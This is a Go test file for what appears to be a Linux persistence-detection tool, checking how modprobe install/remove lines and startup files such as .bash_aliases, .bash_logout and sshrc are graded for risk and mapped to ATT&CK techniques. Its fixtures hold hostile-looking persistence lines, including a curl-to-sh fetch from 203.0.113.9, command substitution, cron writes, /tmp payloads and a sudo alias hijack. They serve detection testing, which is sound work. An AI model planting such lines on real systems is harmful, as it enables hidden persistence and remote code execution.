package baseline

import (
	"strings"
	"testing"
)

func TestModprobeLines(t *testing.T) {
	for line, want := range map[string]string{
		"options snd_hda_intel power_save=1": "",
		"blacklist nouveau":                  "",
		"softdep a pre: b":                   "",
		"alias net-pf-10 off":                "",
		"install":                            "",
		"install a":                          "",
		"install cramfs /bin/true":           "",
		"install usb-storage /usr/bin/false": "",
		"install snd-pcm /sbin/modprobe --ignore-install snd-pcm && /sbin/modprobe snd-seq":                                                                             "",
		"install nf_conntrack /sbin/modprobe --ignore-install nf_conntrack $CMDLINE_OPTS && /sbin/sysctl --quiet --pattern 'net[.]netfilter[.]nf_conntrack.*' --system": "",
		"remove iwlwifi (/sbin/lsmod | grep -o -e ^iwlmvm -e ^iwldvm -e ^iwlwifi | /usr/bin/xargs /sbin/rmmod) && /sbin/modprobe -r mac80211 >/dev/null 2>&1":           "",
		"install a /usr/local/sbin/setup-a":                          "run",
		"install a /opt/x/modprobe a":                                "run",
		"install a insmod /opt/a.ko":                                 "run",
		"install a sysctl -w kernel.modprobe=/opt/x":                 "run",
		"install a echo x > /etc/cron.d/x":                           "run",
		"install a echo x | xargs evil":                              "run",
		"install a echo $(/opt/evil)":                                "run",
		"install a echo `/opt/evil`":                                 "run",
		"install a $X":                                               "run",
		"install a /tmp/x":                                           "risky",
		"remove a /bin/sh /dev/shm/x":                                "risky",
		"install a /sbin/modprobe --ignore-install a; /run/user/0/x": "risky",
		"install a /usr/lib/.x/run":                                  "risky",
		"install a insmod /var/tmp/a.ko":                             "risky",
		"install a modprobe --dirname=/tmp/m a":                      "risky",
		"install a curl http://203.0.113.9/x | sh":                   "risky",
		"blacklist /tmp/x":                                           "",
	} {
		run, risky := modprobeLine(line)
		got := ""
		if risky {
			got = "risky"
		} else if run {
			got = "run"
		}
		if got != want || risky && !run {
			t.Errorf("%q: %q, want %q", line, got, want)
		}
	}
}

func TestStartupPlaces(t *testing.T) {
	for _, tc := range []struct {
		path, line       string
		check, technique string
		severity         string // of a new file
		low, first       bool   // accepted by a first scan, raised on a first look
		group            string
	}{
		{"/home/a/.bash_aliases", "alias ll='ls -l'", "S4", "T1546.004", "medium", true, false, "shellmore"},
		{"/home/a/.bash_aliases", "alias sudo='sudo '", "S4", "T1546.004", "high", false, false, "shellmore"},
		{"/home/a/.bash_aliases", "alias t='cd /tmp/work'", "S4", "T1546.004", "high", false, false, "shellmore"},
		{"/home/a/.bash_aliases", "alias sudo='/home/a/.x/sudo'", "S4", "T1546.004", "high", false, true, "shellmore"},
		{"/home/a/.bash_logout", "/tmp/x", "S4", "T1546.004", "high", false, true, "shellmore"},
		{"/root/.bash_logout", "[ -x /usr/bin/clear_console ] && /usr/bin/clear_console -q", "S4", "T1546.004", "medium", true, false, "shellmore"},
		{"/etc/skel/.bash_logout", "clear", "S7", "T1546.004", "medium", true, false, "skelmore"},
		{"/etc/skel/.bashrc", "clear", "S7", "T1546.004", "medium", true, false, "skel"},
		{"/home/a/.ssh/rc", `ln -sf "$SSH_AUTH_SOCK" ~/.ssh/agent`, "S7", "T1546", "medium", false, false, "sshrc"},
		{"/etc/ssh/sshrc", "/usr/lib/.x/run &", "S7", "T1546", "high", false, true, "sshrc"},
		{"/etc/modules-load.d/a.conf", "br_netfilter", "S7", "T1547.006", "medium", true, false, "modload"},
		{"/etc/modprobe.d/a.conf", "install cramfs /bin/true", "S7", "T1547.006", "medium", true, false, "modprobe"},
		{"/etc/modprobe.d/a.conf", "install a /opt/a", "S7", "T1547.006", "high", false, false, "modprobe"},
		{"/etc/modprobe.d/a.conf", "install a /tmp/a", "S7", "T1547.006", "high", false, true, "modprobe"},
		{"/home/a/.bashrc", "/tmp/x", "S4", "T1546.004", "high", false, false, ""},
	} {
		it := autorunItem(t, tc.path, tc.line)
		f, ok := DriftFinding(it, nil)
		if !ok || f.CheckID != tc.check || f.Technique != tc.technique || string(f.Severity) != tc.severity {
			t.Errorf("%s %q: %+v", tc.path, tc.line, f)
		}
		if LowRisk(it) != tc.low || RiskyFirstLook(it) != tc.first || SourceGroup(it) != tc.group {
			t.Errorf("%s %q: low %v, first look %v, group %q", tc.path, tc.line, LowRisk(it), RiskyFirstLook(it), SourceGroup(it))
		}
		if q := Question(it); !strings.Contains(q, tc.path) {
			t.Errorf("question %q", q)
		}
	}
	// An install line split over two lines is one.
	if it := autorunItem(t, "/etc/modprobe.d/a.conf", `install a \`, "/tmp/x"); it.Data["risky"] == "" {
		t.Error("a continued line is not risky")
	}
	// A line that was there before does not raise a later edit.
	old := autorunItem(t, "/etc/modprobe.d/a.conf", "install a /opt/a")
	if f, _ := DriftFinding(autorunItem(t, "/etc/modprobe.d/a.conf", "install a /opt/a", "blacklist b"), &old); f.Severity != "medium" {
		t.Errorf("edit: %s", f.Severity)
	}
}
